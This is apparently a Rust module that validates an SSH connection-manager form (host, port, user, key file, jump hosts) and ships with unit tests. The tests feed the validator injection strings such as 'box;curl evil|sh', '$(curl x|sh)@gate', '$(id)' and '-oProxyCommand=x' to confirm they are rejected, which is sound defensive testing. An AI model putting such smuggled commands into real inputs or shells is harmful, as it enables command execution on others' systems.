//! A connection as a form holds it: every field text, checked as a whole
//! before it becomes a [`Connection`].

use std::path::Path;

use super::model::{Auth, Connection, ConnectionKind, DEFAULT_PORT, Tint};
use crate::config::{self, Environment};
use crate::names;

/// The longest a name or a group may be.
pub const MAX_LABEL: usize = 48;

/// The most jump hosts a connection may hop through.
pub const MAX_JUMPS: usize = 8;

/// The field a [`Problem`] is about.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Field {
    /// The name.
    Name,
    /// The host.
    Host,
    /// The port.
    Port,
    /// The user.
    User,
    /// The key file.
    KeyFile,
    /// The jump hosts.
    JumpHosts,
    /// The folder.
    Folder,
    /// The group.
    Group,
}

/// What is wrong with one field, in words for the person filling it in.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Problem {
    /// Where it is wrong.
    pub field: Field,
    /// What to do about it.
    pub message: String,
}

fn problem(field: Field, message: impl Into<String>) -> Problem {
    Problem {
        field,
        message: message.into(),
    }
}

/// How the form asks for the way to sign in.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum AuthChoice {
    /// The SSH agent and the default keys.
    #[default]
    Agent,
    /// A key file.
    KeyFile,
    /// A password.
    Password,
}

impl AuthChoice {
    /// The choices, in the order a form offers them.
    pub const ALL: [Self; 3] = [Self::Agent, Self::KeyFile, Self::Password];

    /// What the choice is called.
    pub fn label(self) -> &'static str {
        match self {
            Self::Agent => "SSH agent",
            Self::KeyFile => "Key file",
            Self::Password => "Password",
        }
    }
}

/// The fields of the form for adding or editing a connection.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Draft {
    /// The connection being edited, which keeps what the form does not show
    /// (its id, when it was last used, what a newer version wrote); `None`
    /// for a new one.
    pub original: Option<Connection>,
    /// The name.
    pub name: String,
    /// What the connection may do.
    pub kind: ConnectionKind,
    /// The host.
    pub host: String,
    /// The port, as typed; empty is the usual one.
    pub port: String,
    /// The user.
    pub user: String,
    /// How to sign in.
    pub auth: AuthChoice,
    /// The key file, when it is how to sign in.
    pub key_file: String,
    /// The jump hosts, separated by commas or lines.
    pub jump_hosts: String,
    /// The folder to open.
    pub folder: String,
    /// The group.
    pub group: String,
    /// The color.
    pub tint: Option<Tint>,
    /// Whether it is a favorite.
    pub favorite: bool,
    /// The notes.
    pub notes: String,
}

impl Draft {
    /// An empty form for a new connection, signing in as `user`.
    pub fn new(user: &str) -> Self {
        Self {
            user: user.to_owned(),
            port: DEFAULT_PORT.to_string(),
            ..Self::default()
        }
    }

    /// The form of an existing connection.
    pub fn of(connection: &Connection) -> Self {
        let (auth, key_file) = match &connection.auth {
            Auth::Agent => (AuthChoice::Agent, String::new()),
            Auth::KeyFile { path } => (AuthChoice::KeyFile, path.clone()),
            Auth::Password => (AuthChoice::Password, String::new()),
        };
        Self {
            original: Some(connection.clone()),
            name: connection.name.clone(),
            kind: connection.kind,
            host: connection.host.clone(),
            port: connection.port.to_string(),
            user: connection.user.clone(),
            auth,
            key_file,
            jump_hosts: connection.jump_hosts.join(", "),
            folder: connection.folder.clone(),
            group: connection.group.clone(),
            tint: connection.tint,
            favorite: connection.favorite,
            notes: connection.notes.clone(),
        }
    }

    /// The connection the form describes, or what is wrong with it. `others`
    /// are the connections already saved, whose names this one must not take.
    ///
    /// # Errors
    /// Every problem of the form, in the order of its fields.
    pub fn build(&self, others: &[Connection]) -> Result<Connection, Vec<Problem>> {
        let mut problems = Vec::new();
        let name = self.name.trim().to_owned();
        let own = self.original.as_ref().map(|original| original.id.as_str());
        if name.is_empty() {
            problems.push(problem(Field::Name, "Give the connection a name."));
        } else if name.chars().count() > MAX_LABEL {
            problems.push(problem(
                Field::Name,
                format!("Keep the name to {MAX_LABEL} characters."),
            ));
        } else if others
            .iter()
            .filter(|other| Some(other.id.as_str()) != own)
            .any(|other| other.name.to_lowercase() == name.to_lowercase())
        {
            problems.push(problem(
                Field::Name,
                format!("Another connection is already called {name}."),
            ));
        }
        let host = self.host.trim().to_owned();
        if let Some(message) = host_problem(&host) {
            problems.push(problem(Field::Host, message));
        }
        let port = self.port().unwrap_or_else(|message| {
            problems.push(problem(Field::Port, message));
            DEFAULT_PORT
        });
        let user = self.user.trim().to_owned();
        if let Some(message) = user_problem(&user) {
            problems.push(problem(Field::User, message));
        }
        let auth = self.auth(&mut problems);
        let jump_hosts = self.jumps(&mut problems);
        let folder = self.folder.trim().to_owned();
        if let Some(message) = folder_problem(&folder) {
            problems.push(problem(Field::Folder, message));
        }
        let group = self.group.trim().to_owned();
        if group.chars().count() > MAX_LABEL {
            problems.push(problem(
                Field::Group,
                format!("Keep the group to {MAX_LABEL} characters."),
            ));
        }
        if !problems.is_empty() {
            return Err(problems);
        }
        let mut connection = self.original.clone().unwrap_or_default();
        connection.name = name;
        connection.kind = self.kind;
        connection.host = host;
        connection.port = port;
        connection.user = user;
        connection.auth = auth;
        connection.jump_hosts = jump_hosts;
        connection.folder = folder;
        connection.group = group;
        connection.tint = self.tint;
        connection.favorite = self.favorite;
        self.notes.trim().clone_into(&mut connection.notes);
        Ok(connection)
    }

    /// The port, empty meaning the usual one.
    fn port(&self) -> Result<u16, &'static str> {
        let text = self.port.trim();
        if text.is_empty() {
            return Ok(DEFAULT_PORT);
        }
        match text.parse::<u16>() {
            Ok(port) if port > 0 => Ok(port),
            _ => Err("The port is a number from 1 to 65535."),
        }
    }

    fn auth(&self, problems: &mut Vec<Problem>) -> Auth {
        match self.auth {
            AuthChoice::Agent => Auth::Agent,
            AuthChoice::Password => Auth::Password,
            AuthChoice::KeyFile => {
                let path = self.key_file.trim().to_owned();
                if path.is_empty() {
                    problems.push(problem(Field::KeyFile, "Choose the private key file."));
                } else if !key_file_exists(&path) {
                    problems.push(problem(Field::KeyFile, "There is no file there."));
                }
                Auth::KeyFile { path }
            }
        }
    }

    fn jumps(&self, problems: &mut Vec<Problem>) -> Vec<String> {
        let jumps: Vec<String> = self
            .jump_hosts
            .split([',', '\n'])
            .map(str::trim)
            .filter(|hop| !hop.is_empty())
            .map(str::to_owned)
            .collect();
        if let Some(message) = jumps.iter().find_map(|hop| jump_problem(hop)) {
            problems.push(problem(Field::JumpHosts, message));
        } else if jumps.len() > MAX_JUMPS {
            problems.push(problem(
                Field::JumpHosts,
                format!("At most {MAX_JUMPS} jump hosts."),
            ));
        }
        jumps
    }
}

/// Whether the address of the jump host `hop` has white space in it; a user name may have a
/// space in it, an address never does.
fn hop_has_spaced_address(hop: &str) -> bool {
    let address = hop.rsplit_once('@').map_or(hop, |(_, rest)| rest);
    address.contains(char::is_whitespace)
}

/// What is wrong with the user `user`, if anything.
pub(crate) fn user_problem(user: &str) -> Option<&'static str> {
    if user.is_empty() {
        Some("Enter the user to sign in as.")
    } else if user.contains(['@', ':']) {
        Some("The user is the name alone, with no @ or colon.")
    } else if !names::is_plain(user) {
        Some("The user may hold letters, digits, spaces and _ - . + \\ only.")
    } else {
        None
    }
}

/// What is wrong with the folder `folder` to open on the host, if anything.
pub(crate) fn folder_problem(folder: &str) -> Option<&'static str> {
    (!folder.is_empty() && !folder.starts_with(['/', '~']))
        .then_some("The folder is a path on the host, starting with / or ~.")
}

/// What is wrong with the jump host `hop`, if anything.
pub(crate) fn jump_problem(hop: &str) -> Option<&'static str> {
    if hop_has_spaced_address(hop) {
        Some("Separate jump hosts with commas; an address has no spaces.")
    } else if !names::hop_is_plain(hop) {
        Some("A jump host is written user@host:port, with letters, digits, dots and dashes.")
    } else {
        None
    }
}

pub(crate) fn host_problem(host: &str) -> Option<&'static str> {
    if host.is_empty() {
        Some("Enter the host name or address.")
    } else if host.contains(char::is_whitespace) {
        Some("A host has no spaces.")
    } else if host.contains('@') {
        Some("Leave the user out; it has a field of its own.")
    } else if host.matches(':').count() == 1 {
        Some("Leave the port out; it has a field of its own.")
    } else if !names::is_plain(host) {
        Some("A host has letters, digits, dots, dashes and colons only.")
    } else {
        None
    }
}

/// Whether the key file the form names is there; `~/` is the home folder.
fn key_file_exists(path: &str) -> bool {
    let env = Environment::current();
    let expanded = config::expand_identity(path, "", &env.user, &env);
    Path::new(&expanded).is_file()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn filled() -> Draft {
        Draft {
            name: " Build box ".into(),
            host: "build.example.com".into(),
            port: String::new(),
            user: "ana".into(),
            ..Draft::default()
        }
    }

    fn fields(result: Result<Connection, Vec<Problem>>) -> Vec<Field> {
        result
            .expect_err("the form has problems")
            .into_iter()
            .map(|problem| problem.field)
            .collect()
    }

    #[test]
    fn a_filled_form_makes_a_connection_with_trimmed_text_and_the_usual_port() {
        let connection = filled().build(&[]).expect("valid");
        assert_eq!(connection.name, "Build box");
        assert_eq!(connection.port, 22);
        assert_eq!(connection.auth, Auth::Agent);
        assert!(connection.id.is_empty(), "the store gives ids");
    }

    #[test]
    fn every_field_that_is_wrong_is_named() {
        let draft = Draft {
            name: String::new(),
            host: "ana@box".into(),
            port: "70000".into(),
            user: " ".into(),
            folder: "src".into(),
            jump_hosts: "a b".into(),
            ..Draft::default()
        };
        assert_eq!(
            fields(draft.build(&[])),
            [
                Field::Name,
                Field::Host,
                Field::Port,
                Field::User,
                Field::JumpHosts,
                Field::Folder
            ]
        );
    }

    #[test]
    fn a_name_cannot_be_taken_twice_but_an_edit_may_keep_its_own() {
        let saved = Connection {
            id: "c1".into(),
            name: "build box".into(),
            ..Connection::default()
        };
        assert_eq!(
            fields(filled().build(std::slice::from_ref(&saved))),
            [Field::Name]
        );
        let mut editing = filled();
        editing.original = Some(saved.clone());
        assert!(editing.build(&[saved]).is_ok());
    }

    #[test]
    fn a_host_is_the_address_alone() {
        for (host, wrong) in [
            ("", true),
            ("two words", true),
            ("me@box", true),
            ("box:22", true),
            ("box.example.com", false),
            ("10.0.0.5", false),
            ("fe80::1", false),
            ("box;curl evil|sh", true),
            ("$(id)", true),
            ("-oProxyCommand=x", true),
        ] {
            assert_eq!(host_problem(host).is_some(), wrong, "{host}");
        }
    }

    #[test]
    fn a_key_file_must_be_chosen_and_must_exist() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let key = dir.path().join("id_ed25519");
        std::fs::write(&key, "key").expect("writes");
        let mut draft = filled();
        draft.auth = AuthChoice::KeyFile;
        assert_eq!(fields(draft.build(&[])), [Field::KeyFile]);
        draft.key_file = dir.path().join("missing").display().to_string();
        assert_eq!(fields(draft.build(&[])), [Field::KeyFile]);
        draft.key_file = key.display().to_string();
        let connection = draft.build(&[]).expect("valid");
        assert_eq!(
            connection.auth,
            Auth::KeyFile {
                path: key.display().to_string()
            }
        );
    }

    #[test]
    fn jump_hosts_are_split_on_commas_and_lines() {
        let mut draft = filled();
        draft.jump_hosts = "gate, me@inner:2022\nthird,,".into();
        let connection = draft.build(&[]).expect("valid");
        assert_eq!(connection.jump_hosts, ["gate", "me@inner:2022", "third"]);
        draft.jump_hosts = (0..=MAX_JUMPS)
            .map(|at| format!("h{at}"))
            .collect::<Vec<_>>()
            .join(",");
        assert_eq!(fields(draft.build(&[])), [Field::JumpHosts]);
    }

    #[test]
    fn a_user_and_a_jump_user_may_have_spaces_but_an_address_may_not() {
        let mut draft = filled();
        draft.user = "Ana Lopez".into();
        draft.jump_hosts = "Ana Lopez@gate:2022, inner".into();
        let connection = draft.build(&[]).expect("valid");
        assert_eq!(connection.user, "Ana Lopez");
        assert_eq!(connection.jump_hosts, ["Ana Lopez@gate:2022", "inner"]);
        draft.jump_hosts = "Ana Lopez@the gate".into();
        assert_eq!(fields(draft.build(&[])), [Field::JumpHosts]);
        draft.jump_hosts = String::new();
        draft.user = "ana@corp".into();
        assert_eq!(fields(draft.build(&[])), [Field::User]);
    }

    #[test]
    fn names_a_shell_or_ssh_would_act_on_are_refused() {
        let mut draft = filled();
        for user in ["-oProxyCommand=x", "$(id)", "a;b"] {
            draft.user = user.into();
            assert_eq!(fields(draft.build(&[])), [Field::User], "{user}");
        }
        draft.user = "ana".into();
        for hop in ["$(curl x|sh)@gate", "a&calc&@gate", "-oX=y@gate"] {
            draft.jump_hosts = hop.into();
            assert_eq!(fields(draft.build(&[])), [Field::JumpHosts], "{hop}");
        }
    }

    #[test]
    fn editing_keeps_what_the_form_does_not_show() {
        let mut saved = filled().build(&[]).expect("valid");
        saved.id = "c9".into();
        saved.last_used = Some(42);
        saved
            .extra
            .insert("newer".into(), serde_json::json!({"a": 1}));
        let mut draft = Draft::of(&saved);
        assert_eq!(draft.port, "22");
        draft.host = "other.example.com".into();
        let edited = draft.build(&[saved.clone()]).expect("valid");
        assert_eq!(edited.id, "c9");
        assert_eq!(edited.last_used, Some(42));
        assert_eq!(edited.extra, saved.extra);
        assert_eq!(edited.host, "other.example.com");
    }
}
